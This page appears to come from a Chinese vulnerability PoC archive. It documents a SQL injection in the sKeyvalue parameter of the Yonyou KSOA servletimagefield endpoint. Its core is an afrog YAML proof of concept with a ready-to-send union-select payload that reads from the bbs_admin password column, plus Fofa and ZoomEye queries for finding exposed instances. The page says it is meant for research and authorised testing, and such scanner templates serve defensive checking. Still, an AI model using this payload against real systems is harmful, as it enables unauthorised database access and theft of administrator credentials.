---
title: 'yonyou-ksoa-servletimagefield-skeyvalue-sqli: 用友时空 KSOA servletimagefield 文件 sKeyvalue 参数SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友时空
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ksoa-servletimagefield-skeyvalue-sqli.yaml
biupoc_url: https://poc.biu.life/ti/AIP0XJNeD6jKsrQhFVUvSvnkLLr-G_MZmrUxT0mZgLhWem5_jVbeVZs7QPQcWKLCySLjdoRD2LKs_tXElta9jnS_WrwPELhvlj6mrQixarVwpdi2CxG6YT0mOJkSFt5HJUPCflVIhAVwUePIxiLvVicM-OScbAImzfrs7Pcndog
references:
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://stack.chaitin.com/vuldb/detail/efe7257f-2bd0-4e07-8272-e175064347ad
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BA%20KSOA%20servletimagefield%20%E6%96%87%E4%BB%B6%20sKeyvalue%20%E5%8F%82%E6%95%B0SQL%20%E6%B3%A8%E5%85%A5.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-imagefield%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_44905116/article/details/137008739
- https://www.cnblogs.com/pursue-security/p/17684767.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://blog.csdn.net/qq_33608000/article/details/127156674
- https://github.com/tanjiti/sec_profile/blob/master/README_2023.md
---

# yonyou-ksoa-servletimagefield-skeyvalue-sqli: 用友时空 KSOA servletimagefield 文件 sKeyvalue 参数SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AIP0XJNeD6jKsrQhFVUvSvnkLLr-G_MZmrUxT0mZgLhWem5_jVbeVZs7QPQcWKLCySLjdoRD2LKs_tXElta9jnS_WrwPELhvlj6mrQixarVwpdi2CxG6YT0mOJkSFt5HJUPCflVIhAVwUePIxiLvVicM-OScbAImzfrs7Pcndog) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友时空
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="用友-时空KSOA"ZoomEye: app:"用友时空KSOA"

## PoC

```yaml
id: yonyou-ksoa-servletimagefield-skeyvalue-sqli

info:
  name: 用友时空 KSOA servletimagefield 文件 sKeyvalue 参数SQL 注入漏洞
  author: Observer
  severity: high
  verified: true
  description: |-
    Fofa: app="用友-时空KSOA"
    ZoomEye: app:"用友时空KSOA"
  tags: yonyou,ksoa,sqli
  created: 2023/12/07

rules:
  r0:
    request:
      method: GET
      path: /servlet/imagefield?key=readimage&sImgname=password&sTablename=bbs_admin&sKeyname=id&sKeyvalue=-1'+union+select+sys.fn_varbintohexstr(hashbytes('md5','test'))--+
    expression: response.status == 200 && response.body.bcontains(b'0x098f6bc') 
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-ksoa-servletimagefield-skeyvalue-sqli-用友时空-ksoa-servletimagefield-文件-skeyvalue-参数sq.yaml`](../../pocs/2025/2025_yonyou-ksoa-servletimagefield-skeyvalue-sqli-用友时空-ksoa-servletimagefield-文件-skeyvalue-参数sq.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ksoa-servletimagefield-skeyvalue-sqli.yaml
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://stack.chaitin.com/vuldb/detail/efe7257f-2bd0-4e07-8272-e175064347ad
- https://github.com/ibaiw/2023Hvv/blob/main/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BA%20KSOA%20servletimagefield%20%E6%96%87%E4%BB%B6%20sKeyvalue%20%E5%8F%82%E6%95%B0SQL%20%E6%B3%A8%E5%85%A5.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA-imagefield%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_44905116/article/details/137008739
- https://www.cnblogs.com/pursue-security/p/17684767.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://blog.csdn.net/qq_33608000/article/details/127156674
- https://github.com/tanjiti/sec_profile/blob/master/README_2023.md
